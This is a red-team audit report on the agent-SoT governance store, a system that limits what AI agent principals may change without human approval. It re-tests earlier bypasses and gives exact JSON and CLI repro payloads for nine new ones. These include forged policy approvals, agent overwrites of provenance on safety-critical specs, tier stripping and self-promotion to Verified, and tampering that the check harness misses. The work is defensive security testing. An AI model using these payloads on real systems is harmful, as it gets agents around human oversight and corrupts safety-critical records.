# agent-SoT "Break the Governance" Red-Team Findings (Round 3 / beta.3 Verification)

- **Repository:** `https://github.com/lowry77880/agent-SoT` (fresh clone in `/tmp/redteam3-sot`, HEAD `2d56dbe`)
- **Date:** 2026-12-30 (America/Chicago, UTC-6)
- **Scope:** CLI-only governance testing via `sot.py` using agent principals (`tok-agent-active`, `tok-agent-reviewer`, `tok-agent-revoked`) and unauthenticated CLI calls (no `--principal-token`, expected to fail closed per `challenge/README.md`), full code audit of `sot_pkg/commit_gate.py`, `gov_rules.py`, `gov_conflicts.py`, `gov_principals.py`, `policy.py`, `snapshots.py`, `sync.py`, `rebase.py`, `simulate.py`, and `core.py`, re-verification of all 9 prior bypasses (6 from Round 1 + 3 from Round 2) plus near-misses, direct-disk tamper verification via `sot.py verify`, and challenge harness/doc review.

---

## Executive Summary

- **Core 7 Challenge Invariants (direct data mutation / approval / hold-close / conflict-flatten / Verified-interface / hash-chain / revocation):** All **9 prior bypasses** from Rounds 1 and 2 are **CLOSED**, and all Round 2 near-misses are **CLOSED**. No agent-token bypass was found that directly mutates the protected numeric values of `spec.export_pressure`, `system.methanol_injection`, or `spec.hipps_trip`, closes `hold.thermal_relief`, flattens `system.om_economics` to a single value, promotes `if.pending_boundary` to `Verified`, or writes as `agent.revoked`.
- **New Confirmed Governance Bypasses / Logic Gaps:** **9 new findings** (4 **HIGH**, 4 **MEDIUM** [including 1 MEDIUM-HIGH], 1 **LOW**), covering unauthenticated `policy.updated` + SoD bypass, `_is_candidate_only_revision()` provenance/metadata piggyback on all protected entities, `conflict.resolved` bypassing open holds and dual-party boundaries on non-conflicted fields, `clone_state_shallow()` silently dropping in-log `authority_policy`, `competing[]` conflict tampering, `Preliminary` safety-critical tier stripping, `input_set.defined` agent-reviewer/hold-item gaps, ungoverned `rejected_alternative`/`waiver.granted`/`baseline.created`, and agent `checkpoint --rotate`.

---

## 1. Confirmed New Findings (HEAD `2d56dbe`)

### Finding 1 (HIGH): Unauthenticated `policy.updated` + `approval.recorded` on `policy.authority` bypasses token binding, human-only governance, and Separation of Duties
- **Invariant / Control Broken:** Governance policy authority, fail-closed unauthenticated write protection, and policy Separation of Duties (SoD).
- **Root Cause:**
  - `check_policy_update_authority()` (`sot_pkg/policy.py:176-261`) checks only `_is_policy_admin(role, cur_policy)` (`role in {"owner", "architect", "governance", "admin", "lead"}`) and never checks `principal_type == "human"` or `actor_assurance == "token_bound"`.
  - `check_cr_governance_events()` (`sot_pkg/gov_rules.py:497-684`) has no handler for `policy.updated`, explicitly exempts `sid == "policy.authority"` from `FR-08.approval_target_must_exist` (`gov_rules.py:509`), and `human_approval_trigger(st, "policy.authority", None)` returns `None`.
  - `check_policy_update_authority()` (`policy.py:210-232`) never validates `is_approval_record_authentic()` on `approval_ref`.
- **Impact:** Without any `--principal-token`, an attacker can install an in-log `authority_policy`, AND even when an active policy with `separation_of_duties: true` already exists, the attacker can forge an unauthenticated `approval.recorded` on `policy.authority` (`actor="fake.admin2", role="admin"`) and immediately overwrite the active policy (`actor="fake.admin1", role="admin"`, `approval_ref="evt-0016"`) to `mode="off"`, `separation_of_duties=false`, and `policy_admins=["contributor", "admin"]`.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f1
  S=/tmp/redteam3-sot/sandboxes/repro-f1/store

  # Step 1: Unauthenticated install of strict policy (simulating existing policy with SoD=true)
  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"policy.updated","subject":"policy.authority","actor":"fake.admin1","role":"admin","timestamp":"2026-12-30T14:40:05-06:00","rationale":"install policy","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"policy":{"mode":"enforce","policy_admins":["admin"],"separation_of_duties":true}}}]
  JSON

  # Step 2: Unauthenticated forged approval on policy.authority (exempt from target-must-exist & human check)
  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"approval.recorded","subject":"policy.authority","actor":"fake.admin2","role":"admin","timestamp":"2026-12-30T14:40:06-06:00","rationale":"forged approval","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"decision":"approved"}}]
  JSON

  # Step 3: Unauthenticated overwrite disabling policy & SoD using forged approval_ref evt-0016
  python3 sot.py --root "$S" append - <<'JSON'
  [{"type":"policy.updated","subject":"policy.authority","actor":"fake.admin1","role":"admin","timestamp":"2026-12-30T14:40:07-06:00","rationale":"disable policy","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"approval_ref":"evt-0016","policy":{"mode":"off","policy_admins":["contributor","admin"],"separation_of_duties":false}}}]
  JSON
  ```
- **Observed Result:** All 3 commands exit `0` (`evt-0015`, `evt-0016`, `evt-0017`); `sot.py verify --json` reports `ok: true`.

---

### Finding 2 (HIGH): `_is_candidate_only_revision()` piggyback bypasses `FR-22`, `FR-25`, and `FR-08` for `field_provenance`, `title`, `tags`, `refs`, and arbitrary `$candidates`-keyed fields
- **Invariants / Controls Broken:** Invariants 1, 2, and 3 (integrity of provenance, metadata, and non-candidate fields on `spec.hipps_trip`, `spec.export_pressure`, and `system.methanol_injection`).
- **Root Cause:**
  - `_is_candidate_only_revision()` (`sot_pkg/gov_rules.py:300-322`) does NOT check `p.get("field_provenance")`, `title`, `refs`, or `tags` (unlike `_is_metadata_only_revision()` at lines 291-296).
  - Lines 315-320 classify ANY new dict containing `"$candidates"` (without `"value"`/`"governing"`) as candidate-only.
  - Because `has_gov_data_change` (`gov_rules.py:615-618`) requires `not cand_only`, and `FR-22` (`gov_rules.py:634`) requires `not cand_only`, attaching a dummy `{"$candidates": []}` field causes `FR-22`, `FR-25`, and `FR-08` to be completely skipped even when `field_provenance`, `title`, `tags`, and `refs` are overwritten.
  - Independently, sending `data: {}` with modified `title`, `tags`, or `refs` produces `has_gov_data_change = False`, allowing direct metadata overwrites on `Verified` `safety_critical` entities without even needing `$candidates`.
- **Exact Repro (pure `tok-agent-active`):**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f2
  S=/tmp/redteam3-sot/sandboxes/repro-f2/store
  P=/tmp/redteam3-sot/sandboxes/repro-f2/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"entity.revised","subject":"spec.hipps_trip","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:40:00-06:00","rationale":"cand piggyback","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"title":"TAMPERED HIPPS","tags":["tampered"],"refs":[],"data":{"_probe":{"$candidates":[],"injected_field":"malicious"}},"field_provenance":{"trip_setpoint":{"kind":"assumed","basis":"assumed","rationale":"agent wiped source"}}}},
    {"type":"entity.revised","subject":"spec.export_pressure","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:40:01-06:00","rationale":"cand piggyback","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"title":"TAMPERED EXPORT","data":{"_probe":{"$candidates":[]}},"field_provenance":{"design_pressure":{"kind":"assumed","basis":"assumed","rationale":"agent wiped source"}}}},
    {"type":"entity.revised","subject":"system.methanol_injection","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:40:02-06:00","rationale":"cand piggyback","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"title":"TAMPERED METHANOL","data":{"_probe":{"$candidates":[]}},"field_provenance":{"reduced_design_pressure":{"kind":"assumed","basis":"assumed","rationale":"agent wiped source"}}}}
  ]
  JSON
  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f2 --check
  ```
- **Observed Result:** `EXIT=0` (`evt-0015`..`evt-0017` appended); `spec.hipps_trip.title` becomes `"TAMPERED HIPPS"`, `field_provenance.trip_setpoint` is overwritten to `assumed`, and `_probe` is injected. `sot.py verify --json` reports `ok: true` and `challenge/run.py --check` reports `ALL INVARIANTS INTACT`.

---

### Finding 3 (HIGH): `conflict.resolved` bypasses open holds (`FR-25`) and dual-party approvals (`FR-08`) and does not require the target field to be conflicted
- **Invariants / Controls Broken:** `FR-25` (open hold blocks governed writes) and `FR-08` (dual-party approval required) for any single human reviewer/admin. *(Not directly exploitable by agent tokens, as `validate_conflict_resolved_event` requires `principal_type="human"` + `token_bound`, but breaks store-level hold and dual-party governance invariants.)*
- **Root Cause:** `validate_conflict_resolved_event()` (`sot_pkg/gov_conflicts.py:175-204`) never checks whether `before.field_provenance[field]` is actually conflicted (`is_provenance_conflicted`), never calls `blocking_hold_items()`, and never calls `_check_dual_party()`. `apply_conflict_resolved_event()` (`gov_conflicts.py:124-125`) unconditionally overwrites `ent["data"][field] = p["value"]`.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f3
  S=/tmp/redteam3-sot/sandboxes/repro-f3/store
  P=/tmp/redteam3-sot/sandboxes/repro-f3/principals.json

  # Single human admin overwrites non-conflicted spec.export_pressure.design_pressure while hold.thermal_relief is OPEN and if.pending_boundary has 0 sign-offs:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-admin append - <<'JSON'
  [{"type":"conflict.resolved","subject":"spec.export_pressure","actor":"human.admin","role":"admin","timestamp":"2026-12-30T14:45:07-06:00","rationale":"bypass hold and dual-party via conflict.resolved","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"field":"design_pressure","resolved_by":"human.admin","basis":"decided","source":"DOC-1","value":{"v":999,"unit":"barg"}}}]
  JSON
  ```
- **Observed Result:** `EXIT=0` (`evt-0015` appended); `spec.export_pressure.design_pressure` is overwritten to `999 barg` while `hold.thermal_relief` remains `open` and `if.pending_boundary` has zero sign-offs.

---

### Finding 4 (HIGH): `clone_state_shallow()` drops `st["policy"]` and `st["policy_history"]` (copies non-existent `"policies"` key), disabling in-log `authority_policy` during commit-gate checks
- **Invariant / Control Broken:** `FR-22` tag-based `HUMAN_REQUIRED_TIERS` enforcement (and snapshot/cache persistence of in-log `authority_policy`).
- **Root Cause:** `apply_policy_event()` (`sot_pkg/policy.py:146-147`) stores the active in-log policy at `st["policy"]` and `st["policy_history"]`. However, `clone_state_shallow()` (`sot_pkg/snapshots.py:124`) copies `"policies"` (a non-existent key) and drops `"policy"` and `"policy_history"`. Because `check_cr_governance_events()` (`gov_rules.py:504`) runs on `clone_state_shallow(base_st)`, `_authority_policy_mode(st)` always returns `"off"` whenever the policy is stored in-log via `policy.updated` instead of `manifest.json`.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f4
  S=/tmp/redteam3-sot/sandboxes/repro-f4/store
  P=/tmp/redteam3-sot/sandboxes/repro-f4/principals.json

  # Human admin enables in-log authority_policy mode="enforce" and creates Verified entity tagged "safety_critical"
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-human-admin append - <<'JSON'
  [
    {"type":"policy.updated","subject":"policy.authority","actor":"human.admin","role":"admin","timestamp":"2026-12-30T14:55:00-06:00","rationale":"enable enforce","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"policy":{"mode":"enforce"}}},
    {"type":"entity.created","subject":"spec.tag_protected","actor":"human.admin","role":"admin","timestamp":"2026-12-30T14:55:01-06:00","rationale":"create tag-protected spec","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"kind":"system","title":"Tag Protected","tags":["safety_critical"],"data":{"limit":{"v":100,"unit":"bara"}}}}
  ]
  JSON

  # Contributor agent directly overwrites the Verified safety_critical-tagged entity:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject spec.tag_protected --role contributor --actor agent.worker \
    --data '{"limit":{"v":1,"unit":"bara"}}' --rationale "direct edit"
  ```
- **Observed Result:** `EXIT=0` (`evt-0017` appended); `tok-agent-active` directly overwrote `spec.tag_protected.limit` from `100 bara` to `1 bara` despite `mode="enforce"` and `tags=["safety_critical"]`.

---

### Finding 5 (MEDIUM-HIGH): `tok-agent-active` can tamper/replace `competing[]` values on an open conflict (`system.om_economics`)
- **Invariant / Control Broken:** Invariant 4 (Conflict preservation — integrity of competing values).
- **Root Cause:** `check_conflict_flattening_revision()` (`sot_pkg/gov_conflicts.py:255-259`) only flags `fp_touched = True` if `not is_provenance_conflicted(new_meta)` or `len(new_comp) < len(prev_comp)`. It never verifies that existing `competing[]` entries were preserved.
- **Exact Repro:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f5
  S=/tmp/redteam3-sot/sandboxes/repro-f5/store
  P=/tmp/redteam3-sot/sandboxes/repro-f5/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [{"type":"entity.revised","subject":"system.om_economics","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:35:04-06:00","rationale":"tamper competing values","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"data":{},"field_provenance":{"availability_15yr_annualised_pct":{"kind":"conflicted","competing":[{"value":"99%","source":"FORGED-1"},{"value":"99%","source":"FORGED-2"}]}}}}]
  JSON
  python3 challenge/run.py --dir /tmp/redteam3-sot/sandboxes/repro-f5 --check
  ```
- **Observed Result:** `EXIT=0` (`evt-0015` appended); original `83.3%` vs `86% +/- 1%` competing entries are replaced with `99%` / `FORGED-1` & `FORGED-2`, while `sot.py verify --json` reports `ok: true` and `challenge/run.py --check` reports `ALL INVARIANTS INTACT`.

---

### Finding 6 (MEDIUM): `Preliminary` safety-critical entities allow agents to strip `governance_tier="safety_critical"` and self-promote to `Verified`
- **Invariant / Control Broken:** `FR-22` human-only protection for safety-critical entities.
- **Root Cause:** `gov_rules.py:634-642` only invokes `check_human_principal()` when `entering_approved` or `mutating_approved` (`old_status in _CLOSED_OR_APPROVED_STATUSES`). Stripping `governance_tier: null` on a `Preliminary` entity triggers neither check.
- **Exact Repro:**
  ```bash
  # Given a Preliminary entity spec.prelim_sc with data.governance_tier="safety_critical":
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject spec.prelim_sc --role contributor --actor agent.worker \
    --data '{"governance_tier": null, "trip_setpoint": {"v": 1, "unit": "bara"}}' --rationale "strip tier"
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer \
    propose --type status.changed --subject spec.prelim_sc --status Verified \
    --role reviewer --actor agent.reviewer --rationale "promote after strip"
  ```
- **Observed Result:** Both commands exit `0`; the safety-critical entity is stripped of its tier, modified, and promoted to `Verified` using only agent tokens.

---

### Finding 7 (MEDIUM): `input_set.defined` with `overrides` permits `tok-agent-reviewer` (`principal_type="agent"`) and ignores first-class `hold_item` blocks
- **Invariant / Control Broken:** `FR-22` input-set governance and `FR-25` hold enforcement on input-set overrides.
- **Root Cause:**
  - `check_input_set_governance()` (`sot_pkg/gov_conflicts.py:418`) omits `ptype != "human"` on `input_set.defined` (even though its rule ID is `FR-22.governed_input_set_requires_token_human` and `input_set.promoted` checks `ptype != "human"`).
  - `check_hold_events()` (`sot_pkg/preflight.py:415-422`) checks only inline `entity_hold_checks()`, not first-class `hold_item` entities (`blocking_hold_items()`).
- **Exact Repro:**
  ```bash
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer append - <<'JSON'
  [{"type":"input_set.defined","subject":"is.agent_override","actor":"agent.reviewer","role":"reviewer","timestamp":"2026-12-30T14:45:00-06:00","rationale":"agent override set","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"kind":"baseline","title":"Agent Override Set","members":"*","overrides":{"spec.hipps_trip":{"trip_setpoint":{"v":1,"unit":"bara"}},"spec.export_pressure":{"design_pressure":{"v":999,"unit":"barg"}},"system.methanol_injection":{"reduced_design_pressure":{"v":1,"unit":"barg"}}}}}]
  JSON
  ```
- **Observed Result:** `EXIT=0` (`evt-0015` appended). *(Note: `input_set.promoted` IS properly blocked for `tok-agent-reviewer` with `EXIT=2`, so `@head` and `default_input_set` are not changed.)*

---

### Finding 8 (MEDIUM): Ungoverned entity kind (`rejected_alternative`) and lifecycle events (`waiver.granted`, `baseline.created`) permit agent mutations and `Verified` writes
- **Invariant / Control Broken:** Deny-by-default governance coverage across governed entity kinds and lifecycle events (`FR-16`, waivers, baselines).
- **Root Cause:**
  - `GOVERNED_FREE_DATA_KEYS` (`sot_pkg/gov_conflicts.py:29-33`) omits `rejected_alternative`, so `tok-agent-active` (`contributor`) can rewrite `reason` and `reopen_conditions` on a `Verified` `rejected_alternative` created by `human.admin`.
  - `waiver.granted`, `waiver.closed`, and `baseline.created` have no FR-22 human/role gate in `check_cr_governance_events()`, allowing `tok-agent-active` (`contributor`, `agent`) to append `status="Verified"` `waiver.granted` (targeting `spec.hipps_trip`) and `baseline.created` events.
- **Exact Repro:**
  ```bash
  # 1) Mutate Verified rejected_alternative (ra.alt1 created by human.admin):
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject ra.alt1 --role contributor --actor agent.worker \
    --data '{"reason":"agent rewrote rejected alternative","reopen_conditions":["never"]}' --rationale "mutate ra"

  # 2) Grant Verified waiver targeting spec.hipps_trip and create Verified baseline as contributor agent:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"waiver.granted","subject":"waiver.agent1","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:45:05-06:00","rationale":"agent waiver","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"requirement":"req.1","targets":["spec.hipps_trip"],"residual_risk":"none"}},
    {"type":"baseline.created","subject":"baseline.agent1","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:45:06-06:00","rationale":"agent baseline","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"title":"Agent Baseline"}}
  ]
  JSON
  ```
- **Observed Result:** All commands exit `0`.

---

### Finding 9 (LOW): `sot.py checkpoint --rotate` permits `tok-agent-reviewer` (`principal_type="agent"`)
- **Root Cause:** `commit_checkpoint_locked()` (`sot_pkg/commit_gate.py:362`) checks `assurance != "token_bound" or not can_control_holds(role)` without requiring `principal_type == "human"`.
- **Exact Repro:**
  ```bash
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer \
    checkpoint --rotate --role reviewer --actor agent.reviewer --rationale "agent rotate"
  ```
- **Observed Result:** `EXIT=0` (`evt-0015`, rotated `evt-0001..evt-0014` into `events/archive/segment-0001-0014.jsonl`). `sot.py verify --json` still verifies all archive segments (`ok: true`, `total_events: 15`), so hash-chain integrity is preserved, though agent-triggered log rotation also exposes a harness blind spot in `challenge/run.py --check` (see Section 4).

---

## 2. Status of All 9 Prior Bypasses & Near-Misses (Re-Tested on HEAD `2d56dbe`)

| Prior Finding | Summary | Status | Re-Test Result (HEAD `2d56dbe`) |
| --- | --- | --- | --- |
| **R1-B1 (CRITICAL)** | `sot.py append` principal forgery | **CLOSED** | `EXIT=2`: `[FR-22.identity_binding] event actor 'forged.admin' does not match token-bound principal 'agent.worker' (fail-closed)` |
| **R1-B2 (CRITICAL)** | `sot.py import-delta` skips governance & revocation | **CLOSED** | `EXIT=2`: `[FR-22.human_principal_required]` |
| **R1-B3 (HIGH)** | `sot.py simulate --commit` per-item `role`/`actor` forgery | **CLOSED** | `EXIT=2`: `[FR-22.identity_binding] event actor 'agent.revoked' does not match token-bound principal 'agent.worker' (fail-closed)` |
| **R1-B4 (HIGH)** | `hold_item.data.blocks[]` unprotected while open | **CLOSED** | `EXIT=2`: `[FR-25.hold_scope_protected]` |
| **R1-B5 (MED-HIGH)** | `tok-agent-reviewer` closes open hold | **CLOSED** | `EXIT=2`: `[FR-22.human_principal_required] close/release open hold_item ...` |
| **R1-B6 (MEDIUM)** | Unauthenticated `propose` `conflict_resolution` | **CLOSED** | `EXIT=2`: `[FR-12.conflict_flattening_blocked] cannot embed 'conflict_resolution' inside field_provenance ...` |
| **R2-B1 (CRITICAL)** | Unprotected `interface_boundary.data.party_actors` + pre-creation CR approval | **CLOSED** | `EXIT=2`: `[FR-22.human_principal_required] modify protected interface_boundary ...` AND `[FR-08.approval_target_must_exist]` |
| **R2-B2 (HIGH)** | Two-step `conflict_resolution` pre-injection in `field_provenance` | **CLOSED** | `EXIT=2`: `[FR-12.conflict_flattening_blocked] cannot embed 'conflict_resolution' inside field_provenance ...` |
| **R2-B3 (HIGH)** | Unauthenticated `sot.py checkpoint` bypasses `commit_gate.py` as `agent.revoked` | **CLOSED** | `EXIT=2`: `[FR-22.principal_revoked] actor 'agent.revoked' has been revoked (fail-closed)` |
| **R2 Near-Miss 1** | Unauthenticated `input_set.defined` / `input_set.promoted` | **CLOSED** | Both `EXIT=2`: `[FR-22.governed_input_set_requires_token_human]` |
| **R2 Near-Miss 2** | `simulate --commit` forged `actor`/`role` on non-protected entity silently overwritten | **CLOSED** | `EXIT=2`: `[FR-22.identity_binding]` (now fails closed instead of silently overwriting) |
| **R2 Near-Miss 3** | `import-delta` (`--rebase`) with forged `actor_assurance="token_bound"` | **CLOSED** | `EXIT=2`: `[FR-22.identity_binding] untrusted import-delta cannot import event claiming actor_assurance='token_bound' (fail-closed)` |

---

## 3. Direct Disk Edits & `sot.py verify` Detection (Invariant 6)

| Disk-Tampering Test | `sot.py verify` Result | Exit Code | Notes |
| --- | --- | --- | --- |
| Mid-log edit (`"v": 133` -> `"v": 999` in `events/events.jsonl`) | `ok: false`, `evt-0011: hash mismatch` | `1` | **Detected.** |
| Tail truncation (delete `evt-0014` `principal.revoked`) **without** `--anchor` | `ok: true` | `0` | **Not detected** — expected cryptographic limit of unanchored tail truncation. |
| Tail truncation (delete `evt-0014`) **with** `sot.py anchor export --out` + `verify --anchor` | `ok: false`, `anchor mismatch: store truncated (anchor expects at least seq 14 / evt-0014, store has 13 events)` | `1` | **Detected.** |

---

## 4. Challenge Docs & Harness Clarity Issues

1. **`challenge/run.py --check` ignores rotated archive segments (`challenge/run.py:260, 298`):** `--check` reads only `events/events.jsonl` and does not include `events/archive/segment-*.jsonl`. If `checkpoint --rotate` is run (currently permitted for `tok-agent-reviewer`, Finding 9), `--check` evaluates attribution/revocation checks against only the post-rotation active log.
2. **`challenge/run.py --check` does not check `field_provenance`, `title`/`tags`/`refs`, or `competing[]` entry contents:** Both Finding 2 (wiping `field_provenance` and tampering `title`/`tags` on `spec.hipps_trip`, `spec.export_pressure`, and `system.methanol_injection`) and Finding 5 (replacing `competing[]` values on `system.om_economics`) pass `--check` with `ALL INVARIANTS INTACT`.
3. **Stale terminology in `challenge/README.md` (line 29) and `challenge/run.py` (line 81):** Both still refer to `"an authorized human conflict_resolution record"` rather than the new first-class `conflict.resolved` event type (since embedded `conflict_resolution` is now explicitly rejected).
